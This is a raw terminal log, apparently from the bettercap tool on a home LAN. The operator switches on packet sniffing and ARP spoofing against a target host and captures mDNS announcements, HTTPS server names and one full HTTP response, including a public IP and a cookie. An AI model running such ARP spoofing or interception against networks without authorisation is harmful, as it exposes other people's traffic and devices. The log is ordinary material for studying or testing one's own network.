192.168.1.0/24 > 192.168.1.11  » [13:40:09] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:40:09] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:40:09] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:40:10] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:40:10] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:40:10] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:40:10] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:40:11] [net.sniff.https] sni 192 > https://spclient.wg.spotify.com
192.168.1.0/24 > 192.168.1.11  » [13:40:11] [net.sniff.https] sni 192 > https://spclient.wg.spotify.com
[13:40:11] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » [13:40:11] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » [13:40:11] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » [13:40:11] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » [13:40:11] [net.sniff.mdns] mdns Android-2.local : Android-2.local is 192.168.1.4, 2a02:e0:5b18:3000:976b:e3bb:623e:2ded, 2a02:e0:5b18:3000:3d0b:53e9:f6ab:b2e4, fe80::e1e1:d1b8:bb5d:995c
192.168.1.0/24 > 192.168.1.11  » [13:40:12] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » [13:40:12] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » [13:40:12] [net.sniff.mdns] mdns Android-2.local : Android-2.local is 192.168.1.4, 2a02:e0:5b18:3000:976b:e3bb:623e:2ded, 2a02:e0:5b18:3000:3d0b:53e9:f6ab:b2e4, fe80::e1e1:d1b8:bb5d:995c
192.168.1.0/24 > 192.168.1.11  » [13:40:12] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » [13:40:12] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » [13:40:12] [net.sniff.mdns] mdns Android-2.local : Android-2.local is 192.168.1.4, 2a02:e0:5b18:3000:976b:e3bb:623e:2ded, 2a02:e0:5b18:3000:3d0b:53e9:f6ab:b2e4, fe80::e1e1:d1b8:bb5d:995c
192.168.1.0/24 > 192.168.1.11  » [13:40:12] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » [13:40:12] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » [13:40:12] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » [13:40:12] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » help[13:40:12] [net.sniff.mdns] mdns Android-2.local : Android-2.local is 192.168.1.4, 2a02:e0:5b18:3000:976b:e3bb:623e:2ded, 2a02:e0:5b18:3000:3d0b:53e9:f6ab:b2e4, fe80::e1e1:d1b8:bb5d:995c
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:13] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:13] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:13] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:13] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:13] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:13] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:13] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:13] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:13] [net.sniff.mdns] mdns Android-2.local : Android-2.local is 192.168.1.4, 2a02:e0:5b18:3000:976b:e3bb:623e:2ded, 2a02:e0:5b18:3000:3d0b:53e9:f6ab:b2e4, fe80::e1e1:d1b8:bb5d:995c
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:13] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:13] [net.sniff.mdns] mdns Android-2.local : Android-2.local is 192.168.1.4, 2a02:e0:5b18:3000:976b:e3bb:623e:2ded, 2a02:e0:5b18:3000:3d0b:53e9:f6ab:b2e4, fe80::e1e1:d1b8:bb5d:995c
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:13] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:13] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:13] [net.sniff.mdns] mdns Android-2.local : Unknown query for Android-2.local
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:14] [net.sniff.mdns] mdns Android-2.local : Android-2.local is 192.168.1.4, 2a02:e0:5b18:3000:976b:e3bb:623e:2ded, 2a02:e0:5b18:3000:3d0b:53e9:f6ab:b2e4, fe80::e1e1:d1b8:bb5d:995c
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:15] [net.sniff.mdns] mdns Android-2.local : Android-2.local is 192.168.1.4, 2a02:e0:5b18:3000:976b:e3bb:623e:2ded, 2a02:e0:5b18:3000:3d0b:53e9:f6ab:b2e4, fe80::e1e1:d1b8:bb5d:995c
192.168.1.0/24 > 192.168.1.11  » net.sniff off[13:40:15] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » arp.spoof on[13:40:18] [net.sniff.https] sni MELIH > https://teams.events.data.microsoft.com
192.168.1.0/24 > 192.168.1.11  » arp.spoof on[13:40:18] [net.sniff.https] sni MELIH > https://teams.events.data.microsoft.com
192.168.1.0/24 > 192.168.1.11  » set arp.spoof.target 192.168.1.12[13:40:19] [net.sniff.mdns] mdns Android-2.local : Android-2.local is 192.168.1.4, 2a02:e0:5b18:3000:976b:e3bb:623e:2ded, 2a02:e0:5b18:3000:3d0b:53e9:f6ab:b2e4, fe80::e1e1:d1b8:bb5d:995c
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:22] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:22] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » help[13:40:22] [net.sniff.mdns] mdns Android-2.local : Android-2.local is 192.168.1.4, 2a02:e0:5b18:3000:976b:e3bb:623e:2ded, 2a02:e0:5b18:3000:3d0b:53e9:f6ab:b2e4, fe80::e1e1:d1b8:bb5d:995c
192.168.1.0/24 > 192.168.1.11  » [13:40:24] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:40:25] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:40:29] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:40:30] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » net.sniff on[13:40:31] [net.sniff.mdns] mdns Android-2.local : Android-2.local is 192.168.1.4, 2a02:e0:5b18:3000:976b:e3bb:623e:2ded, 2a02:e0:5b18:3000:3d0b:53e9:f6ab:b2e4, fe80::e1e1:d1b8:bb5d:995c
192.168.1.0/24 > 192.168.1.11  » [13:40:34] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:40:35] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » n[13:40:39] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » n[13:40:39] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » n[13:40:39] [net.sniff.http.request] http 192 GET ipv4.icanhazip.com:80/
192.168.1.0/24 > 192.168.1.11  » n[13:40:39] [net.sniff.http.request] http 192 GET ipv4.icanhazip.com:80/
192.168.1.0/24 > 192.168.1.11  » net[13:40:40] [net.sniff.http.response] http 192:55578 200 OK -> 3.96.83.43 (13 B text/plain)

HTTP/1.1 200 OK
Content-Length: 13
Access-Control-Allow-Methods: GET
Server: cloudflare
Cf-Ray: 761db2941a25fcf9-OTP
Alt-Svc: h3=":443"; ma=86400, h3-29=":443"; ma=86400
Date: Sat, 29 Oct 2022 17:40:39 GMT
Content-Type: text/plain
Connection: keep-alive
Access-Control-Allow-Origin: *
Set-Cookie: __cf_bm=lEZ.gkaOLmktCZ_Kgl6FVOCS11Nr7cPrV8vnivzDc.M-1667065239-0-AZ9GfgXTTNYIaD7s7Lf1IIYb7QxpMIWhoze8tIdKJ3KZZ/7tMFw9/KpAhaneIfbQMxm173/TMx3NjjNPJkUo8ZI=; path=/; expires=Sat, 29-Oct-22 18:10:39 GMT; domain=.icanhazip.com; HttpOnly                                                                     

176.33.64.20
                                                                                                                                                            

192.168.1.0/24 > 192.168.1.11  » net[13:40:40] [net.sniff.http.response] http 192:55578 200 OK -> 3.96.83.43 (13 B text/plain)

HTTP/1.1 200 OK
Access-Control-Allow-Methods: GET
Cf-Ray: 761db2941a25fcf9-OTP
Alt-Svc: h3=":443"; ma=86400, h3-29=":443"; ma=86400
Content-Type: text/plain
Content-Length: 13
Access-Control-Allow-Origin: *
Server: cloudflare
Date: Sat, 29 Oct 2022 17:40:39 GMT
Connection: keep-alive
Set-Cookie: __cf_bm=lEZ.gkaOLmktCZ_Kgl6FVOCS11Nr7cPrV8vnivzDc.M-1667065239-0-AZ9GfgXTTNYIaD7s7Lf1IIYb7QxpMIWhoze8tIdKJ3KZZ/7tMFw9/KpAhaneIfbQMxm173/TMx3NjjNPJkUo8ZI=; path=/; expires=Sat, 29-Oct-22 18:10:39 GMT; domain=.icanhazip.com; HttpOnly                                                                     

176.33.64.20
                                                                                                                                                            

192.168.1.0/24 > 192.168.1.11  » net[13:40:40] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » net[13:40:40] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » net/[13:40:43] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » net/[13:40:43] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » net.sn'[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Cosmos._androidtvremote2._tcp.local
192.168.1.0/24 > 192.168.1.11  » net.sn'[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn'[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn'[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn'[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn'[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn'[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn'[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn'[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn'[13:40:47] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » net.sn'[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Cosmos._androidtvremote2._tcp.local
[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Cosmos._androidtvremote2._tcp.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:47] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
[13:40:48] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » net.sn[13:40:48] [net.sniff.mdns] mdns Android-2.local : Android-2.local is 192.168.1.4, 2a02:e0:5b18:3000:976b:e3bb:623e:2ded, 2a02:e0:5b18:3000:3d0b:53e9:f6ab:b2e4, fe80::e1e1:d1b8:bb5d:995c
192.168.1.0/24 > 192.168.1.11  » net.sni[13:40:49] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » net.sniff p[13:40:50] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » net.sniff off[13:40:52] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » net.sniff off[13:40:52] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » net.sniff off
192.168.1.0/24 > 192.168.1.11  » net.probe off
192.168.1.0/24 > 192.168.1.11  » arp.spoof off
[13:41:16] [sys.log] [inf] arp.spoof waiting for ARP spoofer to stop ...
[13:41:16] [sys.log] [inf] arp.spoof restoring ARP cache of 256 targets.
192.168.1.0/24 > 192.168.1.11  » net.sniff off
